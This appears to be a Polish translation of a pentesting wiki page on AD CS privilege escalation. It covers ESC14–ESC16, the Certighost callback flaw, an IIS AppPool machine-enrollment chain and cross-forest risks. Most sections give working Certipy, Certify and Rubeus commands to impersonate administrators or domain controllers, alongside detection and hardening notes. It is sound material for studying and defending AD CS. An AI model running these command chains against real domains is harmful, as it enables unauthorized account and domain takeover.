ESC14 wykorzystuje **jawne mapowania certyfikatów** w usłudze Active Directory (AD), a konkretnie atrybut `altSecurityIdentities`. Jeśli ten atrybut jest ustawiony (celowo lub wskutek błędnej konfiguracji), atakujący mogą podszywać się pod konta, przedstawiając certyfikaty zgodne z mapowaniem.

#### <span class="translation-source-anchor" id="scenario-a-attacker-can-write-to-altsecurityidentities"></span>Scenariusz A: atakujący może zapisywać atrybut `altSecurityIdentities`

 **Warunek wstępny**: atakujący ma uprawnienia do zapisu atrybutu `altSecurityIdentities` konta docelowego albo uprawnienie do ich nadania w postaci jednego z następujących uprawnień do obiektu AD celu:  
- Zapis właściwości `altSecurityIdentities`  
- Zapis właściwości `Public-Information`  
- Zapis właściwości (wszystkich)  
- `WriteDACL`  
- `WriteOwner`*  
- `GenericWrite`  
- `GenericAll`  
- Właściciel*.
#### <span class="translation-source-anchor" id="scenario-b-target-has-weak-mapping-via-x509rfc822-email"></span>Scenariusz B: cel ma słabe mapowanie X509RFC822 (adres e-mail)

- **Historyczny/warunkowy warunek wstępny**: cel ma słabe mapowanie X509RFC822 w atrybucie `altSecurityIdentities`, a atakujący może edytować atrybut `mail` osoby ubiegającej się o certyfikat, a odpowiedni szablon uwzględnia ten adres e-mail w certyfikacie uwierzytelniania klienta, bez sprzecznego powiązania SID. Uwierzytelnianie wymaga również środowiska, które nadal akceptuje słabe mapowanie; tryb pełnego wymuszania odrzuca mapowania certyfikatów oparte wyłącznie na słabym mapowaniu. Sam zapis atrybutu `mail` to tylko trop.
#### <span class="translation-source-anchor" id="scenario-c-target-has-x509issuersubject-mapping"></span>Scenariusz C: cel ma mapowanie X509IssuerSubject

- **Warunek wstępny**: cel ma słabe jawne mapowanie X509IssuerSubject w atrybucie `altSecurityIdentities`. Atakujący może ustawić atrybut `cn` lub `dNSHostName` podmiotu będącego ofiarą tak, aby odpowiadał podmiotowi mapowania X509IssuerSubject celu. Następnie atakujący może uzyskać certyfikat jako ofiara i użyć go do uwierzytelnienia się jako cel.
#### <span class="translation-source-anchor" id="scenario-d-target-has-x509subjectonly-mapping"></span>Scenariusz D: cel ma mapowanie X509SubjectOnly

- **Warunek wstępny**: Obiekt docelowy ma słabe mapowanie jawne X509SubjectOnly w `altSecurityIdentities`. Atakujący może ustawić atrybut `cn` lub `dNSHostName` podmiotu będącego ofiarą tak, aby pasował do podmiotu mapowania X509SubjectOnly obiektu docelowego. Następnie atakujący może uzyskać certyfikat jako ofiara i użyć go do uwierzytelnienia się jako obiekt docelowy.
### <span class="translation-source-anchor" id="concrete-operations"></span>konkretne działania
#### <span class="translation-source-anchor" id="scenario-a"></span>Scenariusz A

Zażądaj certyfikatu na podstawie szablonu certyfikatu `Machine`

```bash
.\Certify.exe request /ca:<ca> /template:Machine /machine
```

 Zapisz i przekonwertuj certyfikat

```bash
certutil -MergePFX .\esc13.pem .\esc13.pfx
```

 Uwierzytelnij się (za pomocą certyfikatu)

```bash
.\Rubeus.exe asktgt /user:<user> /certificate:C:\esc13.pfx /nowrap
```

Wyczyść (opcjonalnie)

```bash
Remove-AltSecIDMapping -DistinguishedName "CN=TargetUserA,CN=Users,DC=external,DC=local" -MappingString "X509:<I>DC=local,DC=external,CN=external-EXTCA01-CA<SR>250000000000a5e838c6db04f959250000006c"
```

Bardziej szczegółowe metody ataku w różnych scenariuszach opisano tutaj: [adcs-esc14-abuse-technique](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9#aca0).<sup>[[13]](#references)</sup>

## <span class="translation-source-anchor" id="ekuwu-application-policiescve-2024-49019---esc15"></span>EKUwu — zasady aplikacji (CVE-2024-49019) — ESC15

### <span class="translation-source-anchor" id="explanation-16"></span>Objaśnienie

[Oryginalne badania dotyczące ESC15](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc) wyjaśniają, w jaki sposób zasady aplikacji przekazane w żądaniu dotyczącym szablonu V1 mogą zastąpić skonfigurowane rozszerzone użycie klucza na **niezałatanej urzędowej CA**.<sup>[[15]](#references)</sup> Potencjalny cel musi mieć również opublikowany szablon, na który można uzyskać certyfikat, dopuszczający wymagane właściwości podmiotu/żądania i nieposiadający blokującego zatwierdzenia ani wymogu podpisu. Same uprawnienia do rejestracji nie dowodzą, że atak jest możliwy. Użycie agenta żądań certyfikatów może dodatkowo zależeć od odpowiedniego drugiego szablonu i ograniczeń agenta rejestracji; przed stwierdzeniem, że ta ścieżka jest możliwa, sprawdź stan poprawek CA i wynik wydania certyfikatu.

### <span class="translation-source-anchor" id="abuse-7"></span>Nadużycie

[Dokumentacja eskalacji uprawnień Certipy](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc15-arbitrary-application-policy-injection-in-v1-templates-cve-2024-49019-ekuwu) zawiera bardziej szczegółowe przykłady użycia.<sup>[[14]](#references)</sup>


Polecenie `find` narzędzia Certipy może pomóc zidentyfikować szablony V1 potencjalnie podatne na ESC15, jeśli CA nie ma zainstalowanych poprawek.

```bash
certipy find -username cccc@aaa.htb -password aaaaaa -dc-ip 10.0.0.100
```

#### <span class="translation-source-anchor" id="scenario-a-direct-impersonation-via-schannel"></span>Scenariusz A: bezpośrednie podszycie się przez Schannel

**Krok 1: Zażądaj certyfikatu, wstrzykując zasadę aplikacji „Uwierzytelnianie klienta” i docelowy UPN.** Atakujący `attacker@corp.local` obiera za cel `administrator@corp.local`, używając szablonu V1 „WebServer” (który pozwala osobie rejestrującej podać podmiot).

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500' \
    -application-policies 'Client Authentication'
```

- `-template 'WebServer'`: Podatny szablon V1 z opcją „Podmiot podany przez osobę rejestrującą”.
- `-application-policies 'Client Authentication'`: Wstrzykuje OID `1.3.6.1.5.5.7.3.2` do rozszerzenia zasad aplikacji żądania CSR.
- `-upn 'administrator@corp.local'`: Ustawia UPN w SAN, aby umożliwić podszycie się.

**Krok 2: Uwierzytelnij się przez Schannel (LDAPS), używając uzyskanego certyfikatu.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100' -ldap-shell
```

#### <span class="translation-source-anchor" id="scenario-b-pkinitkerberos-impersonation-via-enrollment-agent-abuse"></span>Scenariusz B: podszywanie się przez PKINIT/Kerberos z wykorzystaniem nadużycia agenta rejestracji

**Krok 1: Zażądaj certyfikatu z szablonu V1 (z opcją „Enrollee supplies subject”), wstrzykując zasady aplikacji „Certificate Request Agent”.** Ten certyfikat jest przeznaczony dla atakującego (`attacker@corp.local`), aby mógł zostać agentem rejestracji. Nie określono tu nazwy UPN dla własnej tożsamości atakującego, ponieważ celem jest uzyskanie uprawnień agenta.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -application-policies 'Certificate Request Agent'
```

- `-application-policies 'Certificate Request Agent'`: Wstrzykuje identyfikator OID `1.3.6.1.4.1.311.20.2.1`.

**Krok 2: Użyj certyfikatu „agenta”, aby zażądać certyfikatu w imieniu uprzywilejowanego użytkownika będącego celem.** Jest to krok podobny do ESC3, w którym certyfikat z kroku 1 służy jako certyfikat agenta.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'User' \
    -pfx 'attacker.pfx' -on-behalf-of 'CORP\Administrator'
```

**Krok 3: Uwierzytelnij się jako uprzywilejowany użytkownik za pomocą certyfikatu wystawionego „w imieniu” użytkownika.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

## <span class="translation-source-anchor" id="security-extension-disabled-on-ca-globally-esc16"></span>Wyłączone rozszerzenie zabezpieczeń na urzędzie certyfikacji (globalnie) — ESC16

### <span class="translation-source-anchor" id="explanation-17"></span>Wyjaśnienie

**ESC16 (eskalacja uprawnień przez brak rozszerzenia szOID_NTDS_CA_SECURITY_EXT)** oznacza globalne dla urzędu certyfikacji pomijanie rozszerzenia SID **szOID_NTDS_CA_SECURITY_EXT** . Jest to wskaźnik konfiguracji, a nie dowód na to, że certyfikat może służyć do uwierzytelnienia jako inne konto. Podszywanie się wymaga również kontroli nad odpowiednimi atrybutami konta lub mapowaniem, szablonu uwierzytelniania klienta dopuszczającego rejestrację oraz ścieżki mapowania certyfikatu akceptowanej przez faktyczny kontroler domeny lub usługę. Załatany KDC w trybie pełnego wymuszania odrzuca certyfikaty bez rozszerzenia SID, chyba że mają inne silne mapowanie; opisana poniżej procedura Kerberos oparta wyłącznie na UPN dotyczy starszych KDC lub KDC w trybie zgodności, które nadal akceptują słabe mapowanie. Zobacz [wskazówki firmy Microsoft dotyczące mapowania certyfikatów i wymuszania](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Możesz również zapoznać się z tym artykułem, aby poznać szczegółową zasadę:https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-8"></span>Nadużycie

Poniższy historyczny przykład Kerberos oparty wyłącznie na UPN pochodzi z [dokumentacji ESC16 w Certipy](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally). Wymaga on KDC, który nadal akceptuje wynikowe słabe mapowanie; `StrongCertificateBindingEnforcement=1` nie jest już obsługiwanym obejściem po aktualizacji zabezpieczeń systemu Windows z 9 września 2025 r.<sup>[[14]](#references)</sup>

Aby ustalić, czy środowisko Active Directory Certificate Services (AD CS) jest podatne na **ESC16**

```bash
certipy find -u 'attacker@corp.local' -p '' -dc-ip 10.0.0.100 -stdout -vulnerable
```

**Krok 1: Odczytaj początkowy UPN konta ofiary (opcjonalnie — na potrzeby przywrócenia).**


```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -user 'victim' \
    read
```

**Krok 2: Zmień UPN konta ofiary na `sAMAccountName` administratora będącego celem.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'administrator' \
    -user 'victim' update
```

**Krok 3: (W razie potrzeby) Uzyskaj dane uwierzytelniające konta „ofiary” (np. za pomocą Shadow Credentials).**

```shell
certipy shadow \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -account 'victim' \
    auto
```

**Krok 4: Zażądaj certyfikatu jako użytkownik „ofiara”, korzystając z szablonu uwierzytelniania klienta, do którego konto może się zarejestrować (np. „User”), na urzędzie certyfikacji skonfigurowanym pod kątem ESC16.** Urząd certyfikacji pomija rozszerzenie zabezpieczeń SID w wydanym certyfikacie, ale samo to nie ustanawia użytecznego mapowania uwierzytelniania. Ustaw zmienną środowiskową pamięci podręcznej poświadczeń Kerberos (polecenie powłoki):

```bash
export KRB5CCNAME=victim.ccache
```

Następnie zażądaj certyfikatu:

```bash
certipy req \
    -k -dc-ip '10.0.0.100' \
    -target 'CA.CORP.LOCAL' -ca 'CORP-CA' \
    -template 'User'
```

**Krok 5: Przywróć nazwę UPN konta „ofiary”.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'victim@corp.local' \
    -user 'victim' update
```

**Krok 6: Na starszym kontrolerze KDC lub takim działającym w trybie zgodności, który akceptuje to słabe mapowanie, uwierzytelnij się jako administrator docelowy.**

```bash
certipy auth \
    -dc-ip '10.0.0.100' -pfx 'administrator.pfx' \
    -username 'administrator' -domain 'corp.local'
```

## <span class="translation-source-anchor" id="rogue-ldaplsa-chase-callback-identity-substitution-certighost--cve-2026-54121"></span>Podmiana tożsamości w mechanizmie wywołania zwrotnego LDAP/LSA z nieautoryzowanym przekierowaniem (Certighost / CVE-2026-54121)

### <span class="translation-source-anchor" id="explanation-18"></span>Wyjaśnienie

**Certighost** wykorzystuje **mechanizm śledzenia żądań rejestracji AD CS / ścieżkę wywołania zwrotnego** , w której urząd certyfikacji ufa atrybutom żądania podanym przez wnioskodawcę przy ustalaniu tożsamości, która powinna znaleźć się w wydanym certyfikacie. W publicznym PoC spreparowane żądanie zawiera:<sup>[[1]](#references)[[2]](#references)</sup>

- **`cdc`**: host/adres IP kontrolowany przez atakującego, z którym skontaktuje się urząd certyfikacji
- **`rmd`**: **nazwa DNS docelowego kontrolera domeny** , pod który atakujący chce się podszyć

Jeśli urząd certyfikacji podąży za tym wskazaniem, połączy się z atakującym przez **SMB/LSA (`445`)** oraz **LDAP (`389`)**. Atakujący używa **prawdziwego konta komputera** (zwykle utworzonego z wykorzystaniem domyślnej wartości **`ms-DS-MachineAccountQuota`**), aby sesja wywołania zwrotnego uwierzytelniła się jako prawidłowy podmiot domeny, ale nieautoryzowane usługi zwracają atrybuty tożsamości **docelowego kontrolera domeny** :

- `sAMAccountName`
- `objectSid` / SID
- `dNSHostName`

Jeśli urząd certyfikacji **nie powiąże kryptograficznie zwróconej tożsamości z uwierzytelnionym podmiotem wywołania zwrotnego**, może wydać certyfikat dla **kontrolera domeny** , mimo że sesja została uwierzytelniona jako kontrolowane przez atakującego konto komputera. To sprawia, że błąd ten różni się koncepcyjnie od **Certifried**: zamiast zmieniać atrybuty AD, takie jak `dNSHostName`, atakujący **podmienia dane tożsamości podczas ustalania jej przez wywołanie zwrotne urzędu certyfikacji**.<sup>[[2]](#references)</sup>

**Przydatne warunki wstępne:**

- **Dane uwierzytelniające domeny** użytkownika o niskich uprawnieniach
- Możliwość **utworzenia lub ponownego użycia konta komputera**
- Dostępność sieciowa **urzędu certyfikacji** do kontrolowanych przez atakującego **portów `389` i `445`**
- Podatna/niezałatana ścieżka obsługi żądań urzędu certyfikacji (aktualizacja Microsoftu z **14 lipca 2026 r.** dodała **weryfikację kontrolera domeny dla `cdc`** oraz **porównanie ustalonego identyfikatora SID**)

Utworzony plik **`.pfx`** można następnie wykorzystać do **PKINIT**, uzyskując plik **`.ccache`** , a w opublikowanym przebiegu PoC także **hash NT docelowego kontrolera domeny**, co zwykle wystarcza do **pełnego przejęcia domeny**.

### <span class="translation-source-anchor" id="abuse-9"></span>Nadużycie

Publiczny PoC automatyzuje cały łańcuch:<sup>[[1]](#references)</sup>

1. Utwórz lub ponownie użyj kontrolowanego przez atakującego **konta komputera**.
2. Uruchom **nieautoryzowane nasłuchujące usługi LDAP i SMB/LSA** na portach `389` i `445`.
3. Prześlij żądanie certyfikatu zawierające kontrolowane przez atakującego atrybuty **`cdc`** oraz docelowe **`rmd`** .
4. Pozwól, aby CA uwierzytelnił się wobec nieuczciwych nasłuchujących usług jako kontrolowane konto komputera, ale na zapytania o tożsamość odpowiadaj atrybutami **docelowego kontrolera domeny** .
5. Odbierz podpisany przez CA **certyfikat kontrolera domeny**, a następnie użyj go do **PKINIT**.

```bash
sudo python3 certighost.py -d playground.local -u lowpriv -p 'Password1234' --dc-ip 192.168.1.10
```

Przydatne flagi uruchomieniowe z PoC:

- `--listener <ip>`: jawnie wybierz adres IP wywołania zwrotnego ogłaszany w `cdc`
- `--computer-name <NAME$>`: użyj ponownie istniejącego konta komputera zamiast tworzyć nowe

**Uwagi operacyjne:**

- PoC wymaga uprawnień **root** , ponieważ nasłuchuje na **portach uprzywilejowanych** `389` i `445`.
- Pomyślne wykorzystanie podatności zapisuje lokalnie **certyfikat kontrolera domeny `.pfx`** oraz **plik `.ccache` Kerberos** .
- Ponieważ certyfikat jest mapowany na **konto kontrolera domeny**, dalsze działania mogą obejmować **uwierzytelnianie Kerberos oparte na certyfikacie**, **DCSync** oraz ponowne użycie odzyskanego **skrótu NT konta komputera**.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="iis-apppool-machine-enrollment-to-same-host-administrator"></span>Rejestracja maszyny z puli aplikacji IIS jako Administrator tego samego hosta

Pula IIS działająca jako `ApplicationPoolIdentity` używa **konta komputera** swojego hosta do uzyskiwania dostępu wychodzącego do zasobów sieciowych. Dlatego wykonanie kodu jako `IIS AppPool\<POOL>` pozostaje w tokenie lokalnym ograniczone do niskich uprawnień, ale może przesłać żądanie AD CS, które CA uwierzytelni jako `HOST$`; jest to przejście tożsamości przy ruchu wychodzącym, a nie podszywanie się pod token ani lokalna eskalacja uprawnień w stylu Potato.<sup>[[19]](#references)[[20]](#references)</sup>

Ten łańcuch wymaga hosta IIS dołączonego do domeny, osiągalnego przez RPC urzędu Enterprise CA, opublikowanego szablonu uwierzytelniania komputera, do którego komputer ma uprawnienia rejestracji, obsługi PKINIT oraz łączności z KDC i SMB. Niestandardowa tożsamość puli zmienia podmiot używany przy ruchu wychodzącym, dlatego przed założeniem, że jest to `HOST$`, sprawdź, czy pula rzeczywiście używa `ApplicationPoolIdentity`.<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="attacker-controlled-key-enrollment"></span>Rejestracja z kluczem kontrolowanym przez atakującego

Wygeneruj parę kluczy i CSR poza serwerem IIS, a klucz prywatny zachowaj. Prześlij z przejętego procesu roboczego **wyłącznie CSR** . [PoC Certi-Bhai ASPX](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx) tworzy obiekt `CertificateAuthority.Request`, ustawia `CertificateTemplate:Machine`, wywołuje `ICertRequest::Submit` i zwraca wydany certyfikat. Użyj ciągu konfiguracji CA `CAHOST\CA-NAME`; standardowy szablon `Machine` tworzy temat na podstawie AD, więc dane tematu/SAN podane przez żądającego nie są wymagane.<sup>[[18]](#references)[[19]](#references)[[21]](#references)</sup>

Połącz zwrócony certyfikat z **pasującym zachowanym kluczem**. Polecenie `certutil -MergePFX machine_cert.cer machine_cert.pfx` działa tylko wtedy, gdy system Windows może już skojarzyć certyfikat z dostępnym kluczem prywatnym; w przypadku oddzielnych plików PEM utwórz jawnie plik PKCS#12:<sup>[[19]](#references)[[23]](#references)</sup>

```bash
openssl pkcs12 -export -in machine_cert.cer -inkey machine_cert.key \
  -out machine_cert.pfx -name 'HOST$'
```

Użyj pliku PFX do PKINIT i zachowaj zwrócony TGT komputera w postaci base64, zamiast od razu go wstrzykiwać:<sup>[[5]](#references)[[19]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:HOST$ /domain:DOMAIN /certificate:machine_cert.pfx `
  /password:PFX_PASSWORD /nowrap
```

### <span class="translation-source-anchor" id="s4u2self-plus-same-host-service-substitution"></span>S4U2Self oraz podstawienie usługi na tym samym hoście

S4U2Self pozwala usłudze uzyskać bilet **do samej siebie** zawierający dane autoryzacyjne innego użytkownika. Mając TGT komputera, Rubeus może zażądać takiego biletu dla uprzywilejowanego użytkownika, zmienić nazwę usługi w zwróconym KRB-CRED na CIFS i wstrzyknąć go. To lokalny mechanizm „delegowania do samego siebie”: nie wymaga S4U2Proxy ani wpisu `msDS-AllowedToDelegateTo`.<sup>[[5]](#references)[[17]](#references)[[22]](#references)</sup>

```powershell
Rubeus.exe s4u /self /impersonateuser:Administrator `
  /altservice:cifs/HOST.DOMAIN /ticket:BASE64_MACHINE_TGT /ptt /nowrap

klist
dir \\HOST.DOMAIN\C$
```

Podmieniony bilet może być używany wyłącznie przez usługi na **tym samym koncie/kluczu komputera** (tutaj CIFS na `HOST`). Nie jest to bilet Administratora, którego można używać na innych komputerach w domenie. Ponadto wykazany rezultat to uprzywilejowany dostęp SMB/do systemu plików jako Administrator; uzyskanie lokalnego procesu `NT AUTHORITY\SYSTEM` nadal wymaga osobnego kroku zdalnego wykonania.<sup>[[5]](#references)[[17]](#references)[[19]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-hardening"></span>Wykrywanie i wzmacnianie zabezpieczeń

- Na urzędzie certyfikacji skoreluj zdarzenia usług certyfikacji **4886** (otrzymano żądanie) i **4887** (wydano certyfikat), aby wykrywać nieoczekiwane żądania oparte na szablonie `Machine` wysyłane przez konta serwerów IIS.<sup>[[19]](#references)[[24]](#references)</sup>
- Na kontrolerach domeny zdarzenie **4768** zawiera pola certyfikatu, gdy używane jest uwierzytelnianie wstępne certyfikatem; generuj alerty dotyczące nietypowych żądań TGT PKINIT dla kont serwerów WWW. Następnie sprawdzaj żądania **4769** dotyczące podszywania się pod uprzywilejowaną tożsamość i tego samego hosta. Ponieważ Rubeus `/altservice` zmienia nazwę usługi KRB-CRED po stronie klienta, nie wymagaj, by nazwa usługi w zdarzeniu 4769 po stronie kontrolera domeny brzmiała `cifs`.<sup>[[5]](#references)[[25]](#references)[[26]](#references)</sup>
- Szukaj procesów `w3wp.exe` łączących się z punktami końcowymi RPC urzędu certyfikacji, nieoczekiwanego tworzenia plików ASPX, dostępu do udziałów administracyjnych z uwierzytelnianiem Kerberos oraz aktywności polegającej na zrzucaniu sekretów. W miarę możliwości ogranicz dostęp warstwy aplikacyjnej do RPC urzędu certyfikacji, KDC i SMB, a także usuń uprawnienia komputerów do rejestracji lub szablony uwierzytelniania komputerów, które nie są wymagane operacyjnie.<sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="compromising-forests-with-certificates-explained-in-passive-voice"></span>Wyjaśnienie przejmowania lasów przy użyciu certyfikatów w stronie biernej

### <span class="translation-source-anchor" id="breaking-of-forest-trusts-by-compromised-cas"></span>Zerwanie relacji zaufania między lasami przez przejęte urzędy certyfikacji

Konfiguracja **rejestracji między lasami** jest stosunkowo prosta. **Certyfikat głównego urzędu certyfikacji** z lasu zasobów jest **publikowany przez administratorów w lasach kont** , a certyfikaty **urzędu certyfikacji przedsiębiorstwa** z lasu zasobów są **dodawane do kontenerów `NTAuthCertificates` i AIA w każdym lesie kont**. Dla jasności, takie rozwiązanie daje **urzędowi certyfikacji w lesie zasobów pełną kontrolę** nad wszystkimi pozostałymi lasami, dla których zarządza on infrastrukturą PKI. Jeśli ten urząd certyfikacji zostanie **przejęty przez atakujących**, mogą oni **sfałszować certyfikaty** dla wszystkich użytkowników zarówno w lesie zasobów, jak i w lasach kont, co narusza granicę bezpieczeństwa lasu.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enrollment-privileges-granted-to-foreign-principals"></span>Uprawnienia do rejestracji przyznane podmiotom zewnętrznym

W środowiskach wielolasowych należy zachować ostrożność w przypadku urzędów certyfikacji przedsiębiorstwa, które **publikują szablony certyfikatów** umożliwiające **uwierzytelnionym użytkownikom lub podmiotom zewnętrznym** (użytkownikom/grupom spoza lasu, do którego należy urząd certyfikacji przedsiębiorstwa) **rejestrację i edycję**.\
Po uwierzytelnieniu przez relację zaufania usługa AD dodaje identyfikator SID **Authenticated Users** do tokenu użytkownika. W związku z tym, jeśli domena ma urząd certyfikacji przedsiębiorstwa z szablonem, który **przyznaje grupie Authenticated Users uprawnienia do rejestracji**, użytkownik z innego lasu może potencjalnie **zarejestrować się przy użyciu tego szablonu**. Podobnie, jeśli szablon **jawnie przyznaje podmiotowi zewnętrznemu uprawnienia do rejestracji**, powstaje w ten sposób **relacja kontroli dostępu między lasami**, która umożliwia podmiotowi z jednego lasu **rejestrację przy użyciu szablonu z innego lasu**.

Oba scenariusze prowadzą do **zwiększenia powierzchni ataku** między lasami. Ustawienia szablonu certyfikatu mogą zostać wykorzystane przez atakującego do uzyskania dodatkowych uprawnień w obcej domenie.<sup>[[6]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [repozytorium PoC aniqfakhrul/CVE-2026-54121](https://github.com/aniqfakhrul/CVE-2026-54121)
- [2] [H0j3n — analiza techniczna Certighost](https://gist.github.com/H0j3n/a5ef2609b5f2944ac2390a191a534c26)
- [3] [Certify 2.0 — blog SpecterOps](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [5] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [6] [SpecterOps — Certified Pre-Owned: nadużywanie usług certyfikatów Active Directory](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [7] [Oliver Lyak — Certipy 4.0: ESC9, ESC10, interfejs graficzny BloodHound, nowe metody uwierzytelniania i żądania oraz więcej](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)
- [8] [SpecterOps — Shadow Credentials: nadużywanie mapowania kont w modelu Key Trust w celu przejęcia konta](https://specterops.io/blog/2021/06/17/shadow-credentials-abusing-key-trust-account-mapping-for-account-takeover/)
- [9] [CQure Academy — historia rozszerzonego użycia (lub nadużycia) klucza](https://cqureacademy.com/blog/enhanced-key-usage)
- [10] [Compass Security — przekazywanie uwierzytelnienia do usług certyfikatów AD przez RPC](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)
- [11] [hajo — ESC12: dostęp do powłoki CA ADCS za pomocą YubiHSM](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm)
- [12] [SpecterOps — technika nadużycia ADCS ESC13](https://specterops.io/blog/2024/02/14/adcs-esc13-abuse-technique/)
- [13] [SpecterOps — technika nadużycia ADCS ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [14] [Wiki Certipy — eskalacja uprawnień (ESC1–ESC17)](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [15] [TrustedSec — EKUwu: nie tylko kolejna metoda nadużycia AD CS](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [16] [Furious5 — AD CS ESC16: błędna konfiguracja i wykorzystanie](https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6)
- [17] [Charlie Clark — ponowna analiza „Delegate 2 Thyself”](https://exploit.ph/revisiting-delegate-2-thyself.html)
- [18] [incredibleindishell/Certi-Bhai — PoC rejestracji w AD CS przez IIS](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx)
- [19] [Mannu Linux — eskalacja uprawnień z IIS AppPool przez punkt końcowy RPC AD CS](https://mannulinux.org/2026/08/Privilege-escalation-from-IIS-AppPool-to-NT-AuthoritySYSTEM-via-AD-CS-RPC-endpoint.html)
- [20] [Microsoft — tożsamości pul aplikacji](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)
- [21] [Microsoft — ICertRequest::Submit](https://learn.microsoft.com/en-us/windows/win32/api/certcli/nf-certcli-icertrequest-submit)
- [22] [Microsoft Open Specifications — S4U2self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/02636893-7a1f-4357-af9a-b672e3e3de13)
- [23] [OpenSSL — polecenie pkcs12](https://docs.openssl.org/3.6/man1/openssl-pkcs12/)
- [24] [Microsoft – usługi audytu i certyfikacji](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-certification-services)
- [25] [Microsoft – zdarzenie 4768: zażądano biletu uwierzytelniającego Kerberos](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [26] [Microsoft – zdarzenie 4769: zażądano biletu usługi Kerberos](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- [27] [incredibleindishell/Certi-Bhai – zestaw narzędzi PowerShell do wykorzystywania luk w AD CS](https://github.com/incredibleindishell/Certi-Bhai)

{{#include ../../../banners/hacktricks-training.md}}
